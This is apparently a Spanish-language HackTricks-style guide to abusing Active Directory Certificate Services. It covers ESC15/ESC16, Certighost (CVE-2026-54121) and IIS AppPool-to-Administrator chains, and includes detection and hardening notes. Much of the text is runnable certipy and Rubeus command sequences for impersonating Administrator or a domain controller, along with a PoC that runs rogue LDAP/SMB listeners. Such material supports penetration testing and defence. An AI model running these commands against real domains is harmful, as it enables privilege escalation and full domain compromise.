**Paso 1: Solicita un certificado de una plantilla V1 (con «El solicitante proporciona el asunto») e inyecta la directiva de aplicación «Agente de solicitud de certificados».** Este certificado es para que el atacante (`attacker@corp.local`) se convierta en agente de inscripción. Aquí no se especifica ningún UPN para la identidad del propio atacante, ya que el objetivo es obtener la capacidad de agente.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'WebServer' \
    -application-policies 'Certificate Request Agent'
```

- `-application-policies 'Certificate Request Agent'`: inyecta el OID `1.3.6.1.4.1.311.20.2.1`.

**Paso 2: Usa el certificado de «agente» para solicitar un certificado en nombre de un usuario objetivo con privilegios.** Este paso es similar a ESC3 y utiliza como certificado de agente el certificado del paso 1.

```bash
certipy req \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -target 'CA.CORP.LOCAL' \
    -ca 'CORP-CA' -template 'User' \
    -pfx 'attacker.pfx' -on-behalf-of 'CORP\Administrator'
```

**Paso 3: Autentícate como el usuario con privilegios usando el certificado «en nombre de».**

```bash
certipy auth -pfx 'administrator.pfx' -dc-ip '10.0.0.100'
```

## <span class="translation-source-anchor" id="security-extension-disabled-on-ca-globally-esc16"></span>Extensión de seguridad deshabilitada en la CA (globalmente): ESC16

### <span class="translation-source-anchor" id="explanation-17"></span>Explicación

**ESC16 (elevación de privilegios por ausencia de la extensión szOID_NTDS_CA_SECURITY_EXT)** describe la supresión en toda la CA de la extensión SID **szOID_NTDS_CA_SECURITY_EXT** . Esto es un indicador de configuración, no una prueba de que un certificado pueda autenticarse como otra cuenta. La suplantación también requiere controlar los atributos o la asignación de la cuenta pertinente, una plantilla de autenticación de cliente que permita la inscripción y una ruta de asignación de certificados aceptada por el controlador de dominio o servicio real. Un KDC actualizado en modo de cumplimiento total rechaza los certificados sin una extensión SID, a menos que tengan otra asignación segura; el procedimiento Kerberos basado únicamente en UPN que se describe a continuación se aplica a los KDC más antiguos o en modo de compatibilidad que aún aceptan asignaciones débiles. Consulta [la guía de Microsoft sobre la asignación de certificados y el cumplimiento](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

También puedes consultar este artículo para obtener más información sobre el principio en detalle:https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-8"></span>Uso indebido

El siguiente ejemplo histórico de Kerberos basado únicamente en UPN se basa en [la documentación de ESC16 de Certipy](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc16-security-extension-disabled-on-ca-globally). Requiere un KDC que aún acepte la asignación débil resultante; `StrongCertificateBindingEnforcement=1` ya no es una opción de anulación compatible tras la actualización de seguridad de Windows del 9 de septiembre de 2025.<sup>[[14]](#references)</sup>

Para determinar si el entorno de Active Directory Certificate Services (AD CS) es vulnerable a **ESC16**

```bash
certipy find -u 'attacker@corp.local' -p '' -dc-ip 10.0.0.100 -stdout -vulnerable
```

**Paso 1: Lee el UPN inicial de la cuenta de la víctima (opcional, para restaurarlo).**


```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -user 'victim' \
    read
```

**Paso 2: Actualiza el UPN de la cuenta de la víctima al `sAMAccountName` del administrador objetivo.**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'administrator' \
    -user 'victim' update
```

**Paso 3: (Si es necesario) Obtén las credenciales de la cuenta de la «víctima» (por ejemplo, mediante Shadow Credentials).**

```shell
certipy shadow \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -account 'victim' \
    auto
```

**Paso 4: Solicita un certificado como usuario «víctima» desde una plantilla de autenticación de cliente en la que la cuenta pueda inscribirse (por ejemplo, «Usuario»), en la CA configurada con ESC16.** La CA omite la extensión de seguridad SID del certificado emitido, pero esto por sí solo no establece una asignación de autenticación utilizable. Configura la variable de entorno de la caché de credenciales de Kerberos (comando de shell):

```bash
export KRB5CCNAME=victim.ccache
```

Luego solicita el certificado:

```bash
certipy req \
    -k -dc-ip '10.0.0.100' \
    -target 'CA.CORP.LOCAL' -ca 'CORP-CA' \
    -template 'User'
```

**Paso 5: Restablece el UPN de la cuenta «víctima».**

```bash
certipy account \
    -u 'attacker@corp.local' -p 'Passw0rd!' \
    -dc-ip '10.0.0.100' -upn 'victim@corp.local' \
    -user 'victim' update
```

**Paso 6: En un KDC antiguo o en modo de compatibilidad que acepte esta asignación débil, autentícate como administrador de destino.**

```bash
certipy auth \
    -dc-ip '10.0.0.100' -pfx 'administrator.pfx' \
    -username 'administrator' -domain 'corp.local'
```

## <span class="translation-source-anchor" id="rogue-ldaplsa-chase-callback-identity-substitution-certighost--cve-2026-54121"></span>Sustitución de identidad mediante callback de seguimiento LDAP/LSA fraudulento (Certighost / CVE-2026-54121)

### <span class="translation-source-anchor" id="explanation-18"></span>Explicación

**Certighost** aprovecha una **ruta de seguimiento de inscripción / callback de AD CS** en la que la CA confía en los atributos de solicitud proporcionados por el solicitante para resolver la identidad que debe incluirse en el certificado emitido. En el PoC público, la solicitud manipulada incluye:<sup>[[1]](#references)[[2]](#references)</sup>

- **`cdc`**: host/IP controlado por el atacante al que se conectará la CA
- **`rmd`**: el **nombre DNS del controlador de dominio de destino** que se va a suplantar

Si la CA sigue ese proceso, se conectará al atacante mediante **SMB/LSA (`445`)** y **LDAP (`389`)**. El atacante usa una **cuenta de equipo real** (normalmente creada mediante el valor predeterminado de **`ms-DS-MachineAccountQuota`**), de modo que la sesión de callback se autentica como una entidad de seguridad válida del dominio, pero los servicios fraudulentos devuelven los atributos de identidad del **DC de destino** :

- `sAMAccountName`
- `objectSid` / SID
- `dNSHostName`

Si la CA **no vincula criptográficamente la identidad devuelta a la entidad de seguridad autenticada en el callback**, puede emitir un certificado para el **controlador de dominio** , aunque la sesión se haya autenticado con la cuenta de equipo controlada por el atacante. Esto hace que el error sea conceptualmente distinto de **Certifried**: en lugar de reescribir atributos de AD como `dNSHostName`, el atacante **sustituye los datos de identidad durante la resolución del callback de la CA**.<sup>[[2]](#references)</sup>

**Requisitos previos útiles:**

- **Credenciales de dominio** con pocos privilegios
- Capacidad para **crear o reutilizar una cuenta de equipo**
- Conectividad de red desde la **CA** hasta los **puertos `389` y `445`** controlados por el atacante
- Ruta de solicitud de CA vulnerable / sin actualizar (la actualización de Microsoft del **14 de julio de 2026** añadió la **validación de DC para `cdc`** y una **comparación de SID resuelto**)

El archivo **`.pfx`** resultante puede usarse entonces para **PKINIT**, generando un archivo **`.ccache`** y, en el flujo del PoC publicado, el **hash NT del DC de destino**, lo cual normalmente basta para **comprometer todo el dominio**.

### <span class="translation-source-anchor" id="abuse-9"></span>Uso indebido

El PoC público automatiza toda la cadena:<sup>[[1]](#references)</sup>

1. Crear o reutilizar una **cuenta de equipo** controlada por el atacante.
2. Iniciar **servicios de escucha LDAP y SMB/LSA fraudulentos** en `389` y `445`.
3. Envía una solicitud de certificado con atributos **`cdc`** controlados por el atacante y **`rmd`** de destino.
4. Haz que la CA se autentique ante los escuchas fraudulentos como la cuenta de máquina controlada, pero responde a las consultas de identidad con los atributos del **DC de destino** .
5. Recibe un **certificado de DC** firmado por la CA y úsalo después para **PKINIT**.

```bash
sudo python3 certighost.py -d playground.local -u lowpriv -p 'Password1234' --dc-ip 192.168.1.10
```

Opciones útiles de ejecución del PoC:

- `--listener <ip>`: selecciona explícitamente la IP de retorno anunciada en `cdc`
- `--computer-name <NAME$>`: reutiliza una cuenta de máquina existente en lugar de crear una nueva

**Notas operativas:**

- El PoC necesita **root** porque se vincula a los **puertos privilegiados** `389` y `445`.
- La explotación correcta guarda localmente un **DC `.pfx`** y una **caché `.ccache` de Kerberos** .
- Como el certificado se asigna a una **cuenta de controlador de dominio**, las acciones posteriores pueden incluir **autenticación Kerberos basada en certificados**, **DCSync** y la reutilización del **hash NT de máquina** recuperado.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="iis-apppool-machine-enrollment-to-same-host-administrator"></span>Inscripción de máquina de IIS AppPool para obtener Administrator en el mismo host

Un grupo de aplicaciones de IIS que se ejecuta como `ApplicationPoolIdentity` usa la **cuenta de equipo** de su host para acceder a recursos de red. Por lo tanto, la ejecución de código como `IIS AppPool\<POOL>` sigue teniendo pocos privilegios en el token local, pero puede enviar una solicitud de AD CS que la CA autentica como `HOST$`; esto constituye una transición de identidad saliente, no una suplantación de token ni una elevación local al estilo Potato.<sup>[[19]](#references)[[20]](#references)</sup>

Esta cadena requiere un host de IIS unido al dominio, una CA empresarial accesible mediante RPC, una plantilla de autenticación de máquina publicada para la que el equipo tenga derechos de inscripción, compatibilidad con PKINIT y conectividad con KDC/SMB. Una identidad de grupo personalizada cambia la entidad de seguridad saliente; por tanto, confirma que el grupo use realmente `ApplicationPoolIdentity` antes de dar por sentado que es `HOST$`.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="attacker-controlled-key-enrollment"></span>Inscripción con clave controlada por el atacante

Genera el par de claves y la CSR fuera del servidor IIS y conserva la clave privada. Envía **solo la CSR** desde el proceso de trabajo comprometido. El [PoC ASPX Certi-Bhai](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx) instancia `CertificateAuthority.Request`, establece `CertificateTemplate:Machine`, llama a `ICertRequest::Submit` y devuelve el certificado emitido. Usa la cadena de configuración de la CA `CAHOST\CA-NAME`; una plantilla `Machine` normal construye el asunto a partir de AD, por lo que no se requieren datos de asunto/SAN proporcionados por quien solicita el certificado.<sup>[[18]](#references)[[19]](#references)[[21]](#references)</sup>

Combina el certificado devuelto con la **clave correspondiente que conservaste**. `certutil -MergePFX machine_cert.cer machine_cert.pfx` solo funciona si Windows ya puede asociar el certificado con una clave privada accesible; para archivos PEM separados, crea explícitamente un PKCS#12:<sup>[[19]](#references)[[23]](#references)</sup>

```bash
openssl pkcs12 -export -in machine_cert.cer -inkey machine_cert.key \
  -out machine_cert.pfx -name 'HOST$'
```

Usa el PFX para PKINIT y conserva el TGT de equipo devuelto en formato base64 en lugar de inyectarlo de inmediato:<sup>[[5]](#references)[[19]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:HOST$ /domain:DOMAIN /certificate:machine_cert.pfx `
  /password:PFX_PASSWORD /nowrap
```

### <span class="translation-source-anchor" id="s4u2self-plus-same-host-service-substitution"></span>S4U2Self más sustitución del servicio en el mismo host

S4U2Self permite que un servicio obtenga un ticket **para sí mismo** que contiene los datos de autorización de otro usuario. Con el TGT del equipo, Rubeus puede solicitar ese ticket para un usuario privilegiado, cambiar el nombre del servicio en el KRB-CRED devuelto por CIFS e inyectarlo. Este es el mecanismo local de «delegar a uno mismo»: no requiere S4U2Proxy ni una entrada `msDS-AllowedToDelegateTo`.<sup>[[5]](#references)[[17]](#references)[[22]](#references)</sup>

```powershell
Rubeus.exe s4u /self /impersonateuser:Administrator `
  /altservice:cifs/HOST.DOMAIN /ticket:BASE64_MACHINE_TGT /ptt /nowrap

klist
dir \\HOST.DOMAIN\C$
```

El ticket sustituido solo pueden usarlo los servicios de la **misma cuenta/clave de equipo** (en este caso, CIFS en `HOST`). No es un ticket de Administrador reutilizable en otros equipos del dominio. Además, el resultado demostrado es el acceso privilegiado a SMB/sistema de archivos como Administrador; para obtener un proceso local `NT AUTHORITY\SYSTEM`, aún se necesita un paso de ejecución remota independiente.<sup>[[5]](#references)[[17]](#references)[[19]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-hardening"></span>Detección y refuerzo de la seguridad

- En la CA, correlacione los eventos de Certification Services **4886** (solicitud recibida) y **4887** (emitido) para detectar solicitudes inesperadas de la plantilla `Machine` realizadas por cuentas de servidores IIS.<sup>[[19]](#references)[[24]](#references)</sup>
- En los DC, el evento **4768** incluye campos de certificado cuando se usa la preautenticación mediante certificado; genere alertas ante solicitudes de TGT PKINIT inusuales para cuentas de servidores web. A continuación, revise las solicitudes **4769** que involucren una identidad privilegiada suplantada y el mismo host. Como Rubeus `/altservice` reescribe en el cliente el nombre del servicio del KRB-CRED, no exija que el nombre del servicio en el evento 4769 del lado del DC sea `cifs`.<sup>[[5]](#references)[[25]](#references)[[26]](#references)</sup>
- Busque casos en los que `w3wp.exe` acceda a puntos de conexión RPC de la CA, creación inesperada de archivos ASPX, acceso autenticado mediante Kerberos a recursos compartidos administrativos y actividad de extracción de secretos. Restrinja, cuando sea posible, el acceso de la capa de aplicaciones a RPC de la CA, KDC y SMB, y elimine los permisos de inscripción de equipos o las plantillas de autenticación de máquinas que no sean necesarios para las operaciones.<sup>[[19]](#references)</sup>

## <span class="translation-source-anchor" id="compromising-forests-with-certificates-explained-in-passive-voice"></span>Comprometer bosques con certificados, explicado en voz pasiva

### <span class="translation-source-anchor" id="breaking-of-forest-trusts-by-compromised-cas"></span>Ruptura de relaciones de confianza entre bosques mediante CA comprometidas

La configuración de la **inscripción entre bosques** se simplifica relativamente. El **certificado de la CA raíz** del bosque de recursos se **publica en los bosques de cuentas** por los administradores, y los certificados de la **CA empresarial** del bosque de recursos se **agregan a los contenedores `NTAuthCertificates` y AIA de cada bosque de cuentas**. Para aclararlo, esta configuración otorga a la **CA del bosque de recursos control total** sobre todos los demás bosques para los que administra la PKI. Si esta CA **se ve comprometida por atacantes**, estos podrían **falsificar** certificados para todos los usuarios de los bosques de recursos y de cuentas, quebrantando así el límite de seguridad del bosque.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="enrollment-privileges-granted-to-foreign-principals"></span>Privilegios de inscripción concedidos a entidades de seguridad externas

En entornos con varios bosques, se debe tener cuidado con las CA empresariales que **publican plantillas de certificados** que permiten a **Usuarios autenticados o entidades de seguridad externas** (usuarios o grupos ajenos al bosque al que pertenece la CA empresarial) **inscribirse y editar**.\
Al autenticarse a través de una relación de confianza, AD añade el **SID de Usuarios autenticados** al token del usuario. Por lo tanto, si un dominio tiene una CA empresarial con una plantilla que **concede permisos de inscripción a Usuarios autenticados**, un usuario de otro bosque podría **inscribirse en una plantilla**. Del mismo modo, si una plantilla **concede explícitamente permisos de inscripción a una entidad de seguridad externa**, se **crea así una relación de control de acceso entre bosques** que permite a una entidad de seguridad de un bosque **inscribirse en una plantilla de otro bosque**.

Ambos escenarios provocan un **aumento de la superficie de ataque** de un bosque a otro. Un atacante podría aprovechar la configuración de la plantilla de certificado para obtener privilegios adicionales en un dominio externo.<sup>[[6]](#references)</sup>


## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [Repositorio PoC de aniqfakhrul/CVE-2026-54121](https://github.com/aniqfakhrul/CVE-2026-54121)
- [2] [Análisis técnico de Certighost, de H0j3n](https://gist.github.com/H0j3n/a5ef2609b5f2944ac2390a191a534c26)
- [3] [Certify 2.0: blog de SpecterOps](https://specterops.io/blog/2025/08/11/certify-2-0/)
- [4] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [5] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)
- [6] [SpecterOps: Certified Pre-Owned: abuso de los servicios de certificados de Active Directory](https://specterops.io/wp-content/uploads/sites/3/2022/06/Certified_Pre-Owned.pdf)
- [7] [Oliver Lyak: Certipy 4.0: ESC9, ESC10, interfaz gráfica de BloodHound, nuevos métodos de autenticación y solicitud, y mucho más](https://research.ifcr.dk/certipy-4-0-esc9-esc10-bloodhound-gui-new-authentication-and-request-methods-and-more-7237d88061f7)
- [8] [SpecterOps: credenciales sombra: abuso de la asignación de cuentas de confianza de claves para secuestrar cuentas](https://specterops.io/blog/2021/06/17/shadow-credentials-abusing-key-trust-account-mapping-for-account-takeover/)
- [9] [CQure Academy: la historia del uso (indebido) de Enhanced Key](https://cqureacademy.com/blog/enhanced-key-usage)
- [10] [Compass Security: retransmisión a los servicios de certificados de AD a través de RPC](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/)
- [11] [hajo: ESC12: acceso al shell de la CA de AD CS con YubiHSM](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm)
- [12] [SpecterOps: técnica de abuso de ADCS ESC13](https://specterops.io/blog/2024/02/14/adcs-esc13-abuse-technique/)
- [13] [SpecterOps: técnica de abuso de ADCS ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/)
- [14] [Wiki de Certipy: escalada de privilegios (ESC1-ESC17)](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation)
- [15] [TrustedSec: EKUwu: no es otra vulnerabilidad más de AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [16] [Furious5: AD CS ESC16: configuración incorrecta y explotación](https://medium.com/@muneebnawaz3849/ad-cs-esc16-misconfiguration-and-exploitation-9264e022a8c6)
- [17] [Charlie Clark: una nueva revisión de «Delegate 2 Thyself»](https://exploit.ph/revisiting-delegate-2-thyself.html)
- [18] [incredibleindishell/Certi-Bhai: PoC de inscripción de IIS en AD CS](https://github.com/incredibleindishell/Certi-Bhai/blob/main/IIS_Privilege_escalation/cert.aspx)
- [19] [Mannu Linux: escalada de privilegios desde IIS AppPool a través del punto de conexión RPC de AD CS](https://mannulinux.org/2026/08/Privilege-escalation-from-IIS-AppPool-to-NT-AuthoritySYSTEM-via-AD-CS-RPC-endpoint.html)
- [20] [Microsoft: identidades de grupos de aplicaciones](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
- [21] [Microsoft: ICertRequest::Submit](https://learn.microsoft.com/en-us/windows/win32/api/certcli/nf-certcli-icertrequest-submit)
- [22] [Especificaciones abiertas de Microsoft: S4U2self](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/02636893-7a1f-4357-af9a-b672e3e3de13)
- [23] [OpenSSL: comando pkcs12](https://docs.openssl.org/3.6/man1/openssl-pkcs12/)
- [24] [Microsoft – Servicios de certificación de auditoría](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/audit-certification-services)
- [25] [Microsoft – Evento 4768: se solicitó un ticket de autenticación Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4768)
- [26] [Microsoft – Evento 4769: se solicitó un ticket de servicio Kerberos](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4769)
- [27] [incredibleindishell/Certi-Bhai – kit de herramientas de explotación de AD CS para PowerShell](https://github.com/incredibleindishell/Certi-Bhai)

{{#include ../../../banners/hacktricks-training.md}}
